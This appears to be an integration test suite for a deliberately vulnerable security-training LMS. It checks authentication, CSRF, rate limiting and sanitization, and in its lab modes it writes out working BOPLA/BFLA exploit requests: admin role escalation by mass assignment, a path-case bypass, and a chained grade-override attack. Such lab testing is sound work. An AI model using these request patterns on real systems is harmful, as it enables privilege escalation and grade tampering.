import assert from 'node:assert/strict'
import { and, eq, inArray, like } from 'drizzle-orm'
import { db } from '../db/index.js'
import {
  courses,
  enrollments,
  gradeItems,
  grades,
  rateLimitBuckets,
  users,
} from '../db/schema.js'
import { createSessionForUser, sanitizeClientMetadata } from '../modules/auth/auth.session.js'
import { accumulateQuizTags } from '../modules/reports/reports.quizTagAccum.js'
import {
  loginAccount,
  logoutAccount,
  requestJson,
  withTestServer,
} from './helpers/http.js'

void withTestServer('NTGW Narrowed Lab Security', async (baseUrl) => {
  let studentHeaders: Record<string, string> | null = null
  let lecturerHeaders: Record<string, string> | null = null
  let adminHeaders: Record<string, string> | null = null
  let studentId: string | null = null
  let tempHiddenGradeItemId: number | null = null
  const tempNormalizedItemIds: number[] = []

  try {
    // 1. Health check & pruned routes return 404
    const health = await requestJson<{ service: string; mode: string }>(baseUrl, '/health')
    assert.equal(health.status, 200)
    assert.equal(health.body.data?.service, 'notthatgoodweb-api')
    assert.equal(health.body.data?.mode, 'patched-lab')

    const prunedPaths = [
      '/search?q=test',
      '/categories',
      '/dashboard/timeline',
      '/calendar/events',
      '/notifications',
      '/messages/conversations',
      '/files/private',
      '/assignments/3209504',
      '/quizzes/1',
      '/support/status',
    ]
    for (const p of prunedPaths) {
      const res = await requestJson(baseUrl, p)
      assert.equal(res.status, 404, `Expected 404 for pruned route ${p}, got ${res.status}`)
    }
    console.log('PASS /health & all pruned routes return 404')

    // 2. Unauthenticated requests to core lab endpoints return 401
    assert.equal((await requestJson(baseUrl, '/auth/me')).status, 401)
    assert.equal((await requestJson(baseUrl, '/users/me/profile')).status, 401)
    assert.equal((await requestJson(baseUrl, '/grades/overview')).status, 401)
    assert.equal((await requestJson(baseUrl, '/courses/812679/grades')).status, 401)
    assert.equal((await requestJson(baseUrl, '/reports/learner-script')).status, 401)
    assert.equal((await requestJson(baseUrl, '/reports/learner-script/manage')).status, 401)
    console.log('PASS unauthenticated core routes rejected (401)')

    // 3. HttpOnly cookie auth + cross-origin CSRF protection + logout clearing
    const cookieLoginRes = await fetch(`${baseUrl}/auth/login`, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({ identifier: 'student.demo', password: 'Password123!' }),
    })
    assert.equal(cookieLoginRes.status, 200)
    const setCookieHeader = cookieLoginRes.headers.get('set-cookie') ?? ''
    assert.ok(setCookieHeader.includes('sf_session='))
    assert.ok(setCookieHeader.toLowerCase().includes('httponly'))
    const cookiePair = setCookieHeader.split(';')[0]

    const cookieMe = await requestJson<{ username: string }>(baseUrl, '/auth/me', {
      headers: { Cookie: cookiePair },
    })
    assert.equal(cookieMe.status, 200)
    assert.equal(cookieMe.body.data?.username, 'student.demo')

    const evilCsrf = await requestJson(baseUrl, '/users/me/preferences', {
      method: 'PATCH',
      headers: { Cookie: cookiePair, Origin: 'https://evil.example' },
      body: JSON.stringify({ editMode: true }),
    })
    assert.equal(evilCsrf.status, 403)

    const cookieLogout = await fetch(`${baseUrl}/auth/logout`, {
      method: 'POST',
      headers: { Cookie: cookiePair, Origin: 'http://localhost:5173' },
    })
    assert.equal(cookieLogout.status, 200)
    assert.equal((await requestJson(baseUrl, '/auth/me', { headers: { Cookie: cookiePair } })).status, 401)
    console.log('PASS HttpOnly cookie login/me/CSRF/logout lifecycle')

    // 4. Password length cap (<= 72 bytes)
    const longPasswordRes = await requestJson(baseUrl, '/auth/login', {
      method: 'POST',
      body: JSON.stringify({ identifier: 'student.demo', password: 'A'.repeat(73) }),
    })
    assert.equal(longPasswordRes.status, 400)
    console.log('PASS password >72 chars rejected (400)')

    // Login roles
    const studentLogin = await loginAccount(baseUrl, 'student.demo')
    studentHeaders = studentLogin.headers
    studentId = studentLogin.user.id

    const lecturerLogin = await loginAccount(baseUrl, 'instructor.networks')
    lecturerHeaders = lecturerLogin.headers

    const adminLogin = await loginAccount(baseUrl, 'admin.silverfour')
    adminHeaders = adminLogin.headers

    // 5. Partial preferences PATCH does not clobber unrelated fields (BOPLA/state safety)
    const setFilter = await requestJson<{ courseOverviewFilter: string; editMode: boolean }>(
      baseUrl,
      '/users/me/preferences',
      {
        method: 'PATCH',
        headers: studentHeaders,
        body: JSON.stringify({ courseOverviewFilter: 'starred', editMode: false }),
      },
    )
    assert.equal(setFilter.status, 200)
    const toggleEdit = await requestJson<{ courseOverviewFilter: string; editMode: boolean }>(
      baseUrl,
      '/users/me/preferences',
      {
        method: 'PATCH',
        headers: studentHeaders,
        body: JSON.stringify({ editMode: true }),
      },
    )
    assert.equal(toggleEdit.status, 200)
    assert.equal(toggleEdit.body.data?.courseOverviewFilter, 'starred')
    assert.equal(toggleEdit.body.data?.editMode, true)
    await requestJson(baseUrl, '/users/me/preferences', {
      method: 'PATCH',
      headers: studentHeaders,
      body: JSON.stringify({ resetToDefault: true }),
    })
    console.log('PASS partial preferences PATCH preserves unrelated fields')

    // 6. Enrollment isolation on course gradebook (admin not enrolled -> 403)
    const unenrolledAdminGrades = await requestJson(baseUrl, '/courses/812679/grades', {
      headers: adminHeaders,
    })
    assert.equal(unenrolledAdminGrades.status, 403)
    console.log('PASS course gradebook enforces enrollment (403 for unenrolled user)')

    // 7. Hidden grade item isolation + maxGrade normalization + weight=0 exclusion
    const [secCourse] = await db
      .select({ id: courses.id })
      .from(courses)
      .where(eq(courses.moodleCourseId, 102038))
      .limit(1)
    assert.ok(secCourse)
    const [hiddenItem] = await db
      .insert(gradeItems)
      .values({
        courseId: secCourse.id,
        name: 'Hidden Security Analytics Item',
        maxGrade: '100.00',
        weight: '1.00',
        isHiddenFromStudents: true,
      })
      .returning()
    tempHiddenGradeItemId = hiddenItem.id
    await db.insert(grades).values({
      gradeItemId: hiddenItem.id,
      userId: studentId,
      score: '99.00',
    })
    await db
      .update(enrollments)
      .set({ cachedFinalGrade: '99.00' })
      .where(and(eq(enrollments.userId, studentId), eq(enrollments.courseId, secCourse.id)))

    const progressRep = await requestJson<{ rows: Array<{ finalGrade: number | null }> }>(
      baseUrl,
      '/reports/learner-script/student-progress?courseId=102038',
      { headers: studentHeaders },
    )
    assert.equal(progressRep.status, 200)
    assert.equal(progressRep.body.data?.rows[0]?.finalGrade, null)

    const [scaledQuizItem, zeroWeightItem] = await db
      .insert(gradeItems)
      .values([
        {
          courseId: secCourse.id,
          name: 'Normalized 20pt Quiz Item',
          maxGrade: '20.00',
          weight: '2.00',
          isHiddenFromStudents: false,
        },
        {
          courseId: secCourse.id,
          name: 'Zero Weight Formative Check',
          maxGrade: '10.00',
          weight: '0.00',
          isHiddenFromStudents: false,
        },
      ])
      .returning()
    tempNormalizedItemIds.push(scaledQuizItem.id, zeroWeightItem.id)
    await db.insert(grades).values([
      { gradeItemId: scaledQuizItem.id, userId: studentId, score: '19.00' },
      { gradeItemId: zeroWeightItem.id, userId: studentId, score: '0.00' },
    ])

    const scaledBook = await requestJson<{
      courseTotal: { formattedGrade: string; letterGrade: string | null }
    }>(baseUrl, '/courses/102038/grades', { headers: studentHeaders })
    assert.equal(scaledBook.status, 200)
    assert.equal(scaledBook.body.data?.courseTotal.formattedGrade, '95.00')
    assert.equal(scaledBook.body.data?.courseTotal.letterGrade, 'A')

    const scaledAnalytics = await requestJson<{ rows: Array<{ finalGrade: number | null }> }>(
      baseUrl,
      '/reports/learner-script/student-progress?courseId=102038',
      { headers: studentHeaders },
    )
    assert.equal(scaledAnalytics.status, 200)
    assert.equal(scaledAnalytics.body.data?.rows[0]?.finalGrade, 95)
    console.log('PASS gradebook & analytics hidden-item isolation and weight/maxGrade math')

    // 8. BFLA boundary on /reports/learner-script/manage (student -> 403, lecturer -> 200)
    const studentManage = await requestJson(baseUrl, '/reports/learner-script/manage', {
      headers: studentHeaders,
    })
    assert.equal(studentManage.status, 403)

    const lecturerManage = await requestJson<{
      report: { key: string; canManageReports: boolean }
      rows: Array<{ key: string }>
    }>(baseUrl, '/reports/learner-script/manage', { headers: lecturerHeaders })
    assert.equal(lecturerManage.status, 200)
    assert.equal(lecturerManage.body.data?.report.key, 'manage')
    assert.equal(lecturerManage.body.data?.report.canManageReports, true)
    assert.ok((lecturerManage.body.data?.rows.length ?? 0) >= 2)
    console.log('PASS /reports/learner-script/manage BFLA boundary (student 403, lecturer 200)')

    // 9. /i18n/strings private cache headers & quiz tag duration math
    const i18nRes = await fetch(`${baseUrl}/i18n/strings?lang=en`, { headers: studentHeaders })
    assert.equal(i18nRes.status, 200)
    assert.ok((i18nRes.headers.get('cache-control') ?? '').includes('private'))

    const tagAccum = accumulateQuizTags(
      [
        {
          moduleId: 901,
          questionsJson: [
            { id: 'q1', prompt: 'R1', options: ['a', 'b'], correctIndex: 0, points: 10, tag: 'Routing' },
            { id: 'q2', prompt: 'R2', options: ['a', 'b'], correctIndex: 0, points: 10, tag: 'Routing' },
            { id: 'q3', prompt: 'S1', options: ['a', 'b'], correctIndex: 1, points: 10, tag: 'Security' },
            { id: 'q4', prompt: 'S2', options: ['a', 'b'], correctIndex: 1, points: 10, tag: 'Security' },
          ],
        },
      ],
      new Map([
        [
          901,
          [
            {
              answersJson: { q1: 0, q2: 0, q3: 1, q4: 1 },
              startedAt: new Date('2026-11-17T08:00:00Z'),
              submittedAt: new Date('2026-11-17T08:01:40Z'),
            },
          ],
        ],
      ]),
    )
    assert.deepEqual(tagAccum.get('Routing')?.durationsSeconds, [50])
    assert.deepEqual(tagAccum.get('Security')?.durationsSeconds, [50])

    // 10. Session metadata sanitization & forgot-password rate limit
    const sanitizedProbe = sanitizeClientMetadata({
      userAgent: `Mozilla/5.0\r\nInjected\u0000\u001b[${'a'.repeat(300)}`,
      ipAddress: '203.0.113.5\r\n',
    })
    assert.equal(sanitizedProbe.userAgent?.length, 255)
    assert.equal(sanitizedProbe.ipAddress, '203.0.113.5')

    await db.delete(rateLimitBuckets).where(like(rateLimitBuckets.key, 'auth-%'))
    let hit429 = false
    for (let i = 0; i < 10; i++) {
      const r = await requestJson(baseUrl, '/auth/forgot-password', {
        method: 'POST',
        body: JSON.stringify({ identifier: 'nonexistent.rate.test@silverfour.edu' }),
      })
      if (r.status === 429) {
        hit429 = true
        break
      }
      assert.equal(r.status, 200)
    }
    assert.equal(hit429, true)
    console.log('PASS i18n headers, quiz tag duration, UA sanitization & auth rate limiting')

    // 11. reinathanez cloud-seeded courses, real PDF download & SilverFour purge
    const [reinUser] = await db
      .select()
      .from(users)
      .where(eq(users.username, 'reinathanez'))
      .limit(1)
    assert.ok(reinUser, 'reinathanez account must exist in Cloud DB')
    const reinSess = await createSessionForUser(reinUser, {
      userAgent: 'ntgw-smoke-test',
      ipAddress: '127.0.0.1',
    })
    const reinHeaders = { Authorization: `Bearer ${reinSess.accessToken}` }
    try {
      const reinProfile = await requestJson<{ email: string }>(baseUrl, '/users/me/profile', {
        headers: reinHeaders,
      })
      assert.equal(reinProfile.status, 200)
      assert.ok(!(reinProfile.body.data?.email ?? '').toLowerCase().includes('silverfour'))

      const reinGrades = await requestJson<{ courses: Array<{ moodleCourseId: number | null }> }>(
        baseUrl,
        '/grades/overview',
        { headers: reinHeaders },
      )
      assert.equal(reinGrades.status, 200)
      assert.equal(reinGrades.body.data?.courses.length, 3)

      const boydCourse = await requestJson<{
        materials: Array<{ fileId: string; originalName: string; downloadUrl: string }>
      }>(baseUrl, '/courses/201001/grades', { headers: reinHeaders })
      assert.equal(boydCourse.status, 200)
      assert.ok((boydCourse.body.data?.materials.length ?? 0) >= 1)
      const firstMat = boydCourse.body.data!.materials[0]
      assert.equal(firstMat.originalName, 'vmls-boyd-vandenberghe.pdf')

      const pdfRes = await fetch(`${baseUrl}/courses/201001/materials/${firstMat.fileId}/download`, {
        headers: reinHeaders,
      })
      assert.equal(pdfRes.status, 200)
      assert.ok((pdfRes.headers.get('content-type') ?? '').includes('application/pdf'))
      const pdfBytes = Buffer.from(await pdfRes.arrayBuffer())
      assert.equal(pdfBytes.subarray(0, 5).toString('ascii'), '%PDF-')

      const unenrolledPdfRes = await fetch(
        `${baseUrl}/courses/201001/materials/${firstMat.fileId}/download`,
        { headers: adminHeaders },
      )
      assert.equal(unenrolledPdfRes.status, 403)
      console.log('PASS reinathanez 3 cloud courses, real PDF stream (200/403) & zero SilverFour email')
    } finally {
      await logoutAccount(baseUrl, reinHeaders)
    }

    // 12. Verify BOPLA-1, BOPLA-2, BFLA-1, BFLA-2 in BOTH patched & bfla_bopla modes
    // First, in patched mode: role injection ignored, BFLA-2 blocked (403)
    process.env.LAB_VULN_MODE = 'patched'
    const patchedRoleTry = await requestJson<{ role: string }>(baseUrl, '/users/me/profile', {
      method: 'PATCH',
      headers: studentHeaders,
      body: JSON.stringify({ city: 'Main Campus', role: 'admin' }),
    })
    assert.equal(patchedRoleTry.status, 200)
    assert.equal(patchedRoleTry.body.data?.role, 'student')

    const mathBookPatched = await requestJson<{
      items: Array<{ id: number; isHiddenFromStudents?: boolean }>
    }>(baseUrl, '/courses/201001/grades', { headers: studentHeaders })
    assert.equal(mathBookPatched.status, 200)
    assert.ok(
      (mathBookPatched.body.data?.items ?? []).every((i) => !i.isHiddenFromStudents),
      'patched mode must not expose hidden items',
    )
    const targetGradeItemId = mathBookPatched.body.data!.items[0].id
    const patchedBfla2 = await requestJson(
      baseUrl,
      `/courses/201001/grades/${targetGradeItemId}`,
      {
        method: 'PATCH',
        headers: studentHeaders,
        body: JSON.stringify({ score: 99, feedback: 'Should fail in patched mode' }),
      },
    )
    assert.equal(patchedBfla2.status, 403)
    console.log('PASS patched mode blocks BOPLA-1, BOPLA-2, BFLA-1, BFLA-2')

    // Now switch to bfla_bopla mode: unauthenticated STILL 401, authenticated student reproduces all 4!
    process.env.LAB_VULN_MODE = 'bfla_bopla'
    try {
      const labHealth = await requestJson<{ mode: string }>(baseUrl, '/health')
      assert.equal(labHealth.body.data?.mode, 'bfla-bopla-lab')

      // Unauthenticated STILL 401
      assert.equal((await requestJson(baseUrl, '/reports/learner-script/manage')).status, 401)
      assert.equal(
        (
          await requestJson(baseUrl, `/courses/201001/grades/${targetGradeItemId}`, {
            method: 'PATCH',
            body: JSON.stringify({ score: 100 }),
          })
        ).status,
        401,
      )

      // BOPLA-1: Mass Assignment role escalation (and clean reset back to student)
      const bopla1Escalate = await requestJson<{ role: string }>(baseUrl, '/users/me/profile', {
        method: 'PATCH',
        headers: studentHeaders,
        body: JSON.stringify({ role: 'admin' }),
      })
      assert.equal(bopla1Escalate.status, 200)
      assert.equal(bopla1Escalate.body.data?.role, 'admin')
      const bopla1Reset = await requestJson<{ role: string }>(baseUrl, '/users/me/profile', {
        method: 'PATCH',
        headers: studentHeaders,
        body: JSON.stringify({ role: 'student' }),
      })
      assert.equal(bopla1Reset.status, 200)
      assert.equal(bopla1Reset.body.data?.role, 'student')

      // BOPLA-2: Excessive Data Exposure (hidden grade item + profile internalMetadata)
      const bopla2Grades = await requestJson<{
        items: Array<{ isHiddenFromStudents?: boolean; internalRubricNote?: string }>
      }>(baseUrl, '/courses/201001/grades', { headers: studentHeaders })
      assert.equal(bopla2Grades.status, 200)
      assert.ok(
        (bopla2Grades.body.data?.items ?? []).some(
          (i) => i.isHiddenFromStudents === true && i.internalRubricNote === 'INTERNAL_INSTRUCTOR_CURVE_ONLY',
        ),
        'BOPLA-2 should expose hidden instructor item in raw JSON',
      )
      const bopla2Profile = await requestJson<{ internalMetadata?: { accountRoleInternal: string } }>(
        baseUrl,
        '/users/me/profile',
        { headers: studentHeaders },
      )
      assert.equal(bopla2Profile.status, 200)
      assert.equal(bopla2Profile.body.data?.internalMetadata?.accountRoleInternal, 'student')

      // BFLA-1: Student accesses /reports/learner-script/manage
      const bfla1Res = await requestJson<{ report: { key: string } }>(
        baseUrl,
        '/reports/learner-script/manage',
        { headers: studentHeaders },
      )
      assert.equal(bfla1Res.status, 200)
      assert.equal(bfla1Res.body.data?.report.key, 'manage')

      // BFLA-2: Student invokes instructor grade override on enrolled course (and restores)
      const bfla2Res = await requestJson<{ items: Array<{ id: number; score: number | null }> }>(
        baseUrl,
        `/courses/201001/grades/${targetGradeItemId}`,
        {
          method: 'PATCH',
          headers: studentHeaders,
          body: JSON.stringify({ score: 97, feedback: 'BFLA-2 smoke verification' }),
        },
      )
      assert.equal(bfla2Res.status, 200)
      const updatedItem = bfla2Res.body.data?.items.find((i) => i.id === targetGradeItemId)
      assert.equal(updatedItem?.score, 97)
      await db
        .delete(grades)
        .where(and(eq(grades.gradeItemId, targetGradeItemId), eq(grades.userId, studentId!)))

      console.log('PASS bfla_bopla mode verifies BOPLA-1, BOPLA-2, BFLA-1, BFLA-2 (unauth still 401)')

      // 13. Matrix C: advanced_lab mode (naive v1 blocked 400/403, full certification chain succeeds!)
      process.env.LAB_VULN_MODE = 'advanced_lab'
      const advHealth = await requestJson<{ mode: string }>(baseUrl, '/health')
      assert.equal(advHealth.body.data?.mode, 'advanced-cert-lab')

      // Unauthenticated STILL 401 on new advanced endpoints
      assert.equal(
        (
          await requestJson(baseUrl, '/reports/learner-script/manage', {
            method: 'POST',
            body: JSON.stringify({ action: 'audit_export' }),
          })
        ).status,
        401,
      )
      assert.equal(
        (
          await requestJson(baseUrl, '/courses/201001/grades/reconcile', {
            method: 'POST',
            body: JSON.stringify({
              rubricVerificationTag: '000000000000',
              updates: [{ gradeItemId: targetGradeItemId, score: 100 }],
            }),
          })
        ).status,
        401,
      )

      // Naive v1 payloads MUST FAIL in advanced_lab
      const advNaiveBopla1 = await requestJson(baseUrl, '/users/me/profile', {
        method: 'PATCH',
        headers: studentHeaders,
        body: JSON.stringify({ role: 'admin' }),
      })
      assert.equal(advNaiveBopla1.status, 400)

      const advNaiveBopla2 = await requestJson<{
        items: Array<{ isHiddenFromStudents?: boolean }>
      }>(baseUrl, '/courses/201001/grades', { headers: studentHeaders })
      assert.equal(advNaiveBopla2.status, 200)
      assert.ok((advNaiveBopla2.body.data?.items ?? []).every((i) => !i.isHiddenFromStudents))

      const advNaiveBfla1 = await requestJson(baseUrl, '/reports/learner-script/manage', {
        headers: studentHeaders,
      })
      assert.equal(advNaiveBfla1.status, 403)

      const advNaiveBfla2 = await requestJson(
        baseUrl,
        `/courses/201001/grades/${targetGradeItemId}`,
        {
          method: 'PATCH',
          headers: studentHeaders,
          body: JSON.stringify({ score: 99 }),
        },
      )
      assert.equal(advNaiveBfla2.status, 403)

      // Chained Stage 1 (BOPLA-2): Projection leak reveals reconcileSecretTag & syncSchemaHint
      const advBopla2 = await requestJson<{
        items: Array<{
          isHiddenFromStudents?: boolean
          reconcileSecretTag?: string
          syncSchemaHint?: string
        }>
      }>(baseUrl, '/courses/201001/grades?projection=gradebook_audit_v2', {
        headers: studentHeaders,
      })
      assert.equal(advBopla2.status, 200)
      const leakedItem = (advBopla2.body.data?.items ?? []).find((i) => i.isHiddenFromStudents)
      assert.ok(leakedItem?.reconcileSecretTag, 'BOPLA-2 projection must leak reconcileSecretTag')
      assert.equal(leakedItem?.syncSchemaHint, 'accountSync.capabilityTier')

      // Chained Stage 2 (BOPLA-1): Nested accountSync.capabilityTier escalation + clean reset
      const advBopla1Esc = await requestJson<{ role: string }>(baseUrl, '/users/me/profile', {
        method: 'PATCH',
        headers: studentHeaders,
        body: JSON.stringify({ accountSync: { capabilityTier: 'admin' } }),
      })
      assert.equal(advBopla1Esc.status, 200)
      assert.equal(advBopla1Esc.body.data?.role, 'admin')
      const advBopla1Reset = await requestJson<{ role: string }>(baseUrl, '/users/me/profile', {
        method: 'PATCH',
        headers: studentHeaders,
        body: JSON.stringify({ accountSync: { capabilityTier: 'student' } }),
      })
      assert.equal(advBopla1Reset.status, 200)
      assert.equal(advBopla1Reset.body.data?.role, 'student')

      // Chained Stage 3 (BFLA-1): Case-normalization bypass + POST method-parity bypass
      const advBfla1Case = await requestJson<{ report: { key: string } }>(
        baseUrl,
        '/reports/learner-script/Manage',
        { headers: studentHeaders },
      )
      assert.equal(advBfla1Case.status, 200)
      assert.equal(advBfla1Case.body.data?.report.key, 'manage')

      const advBfla1Post = await requestJson<{ action: string; totalReports: number }>(
        baseUrl,
        '/reports/learner-script/manage',
        {
          method: 'POST',
          headers: studentHeaders,
          body: JSON.stringify({ action: 'audit_export' }),
        },
      )
      assert.equal(advBfla1Post.status, 200)
      assert.equal(advBfla1Post.body.data?.action, 'audit_export')

      // Chained Stage 4 (BFLA-2): Wrong tag -> 403; Valid BOPLA-2 tag + actorMode ta_sync -> 200
      const advBfla2BadTag = await requestJson(baseUrl, '/courses/201001/grades/reconcile', {
        method: 'POST',
        headers: studentHeaders,
        body: JSON.stringify({
          rubricVerificationTag: 'invalidtag00000000000000',
          actorMode: 'ta_sync',
          updates: [{ gradeItemId: targetGradeItemId, score: 96 }],
        }),
      })
      assert.equal(advBfla2BadTag.status, 403)

      const advBfla2Ok = await requestJson<{ items: Array<{ id: number; score: number | null }> }>(
        baseUrl,
        '/courses/201001/grades/reconcile',
        {
          method: 'POST',
          headers: studentHeaders,
          body: JSON.stringify({
            rubricVerificationTag: leakedItem!.reconcileSecretTag,
            actorMode: 'ta_sync',
            updates: [{ gradeItemId: targetGradeItemId, score: 96, feedback: 'Advanced BFLA-2 verified' }],
          }),
        },
      )
      assert.equal(advBfla2Ok.status, 200)
      assert.equal(advBfla2Ok.body.data?.items.find((i) => i.id === targetGradeItemId)?.score, 96)
      await db
        .delete(grades)
        .where(and(eq(grades.gradeItemId, targetGradeItemId), eq(grades.userId, studentId!)))

      console.log('PASS advanced_lab mode blocks naive v1 (400/403) and verifies full 4-stage chain')
    } finally {
      process.env.LAB_VULN_MODE = 'patched'
    }
  } finally {
    if (tempNormalizedItemIds.length > 0 && studentId !== null) {
      await db
        .delete(grades)
        .where(and(inArray(grades.gradeItemId, tempNormalizedItemIds), eq(grades.userId, studentId)))
      await db.delete(gradeItems).where(inArray(gradeItems.id, tempNormalizedItemIds))
    }
    if (tempHiddenGradeItemId !== null && studentId !== null) {
      const [itemRow] = await db
        .select({ courseId: gradeItems.courseId })
        .from(gradeItems)
        .where(eq(gradeItems.id, tempHiddenGradeItemId))
        .limit(1)
      await db
        .delete(grades)
        .where(and(eq(grades.gradeItemId, tempHiddenGradeItemId), eq(grades.userId, studentId)))
      await db.delete(gradeItems).where(eq(gradeItems.id, tempHiddenGradeItemId))
      if (itemRow) {
        await db
          .update(enrollments)
          .set({ cachedFinalGrade: null })
          .where(
            and(eq(enrollments.userId, studentId), eq(enrollments.courseId, itemRow.courseId)),
          )
      }
    }
    await db.delete(rateLimitBuckets).where(like(rateLimitBuckets.key, 'auth-%'))
    if (studentHeaders) await logoutAccount(baseUrl, studentHeaders)
    if (lecturerHeaders) await logoutAccount(baseUrl, lecturerHeaders)
    if (adminHeaders) await logoutAccount(baseUrl, adminHeaders)
  }
})
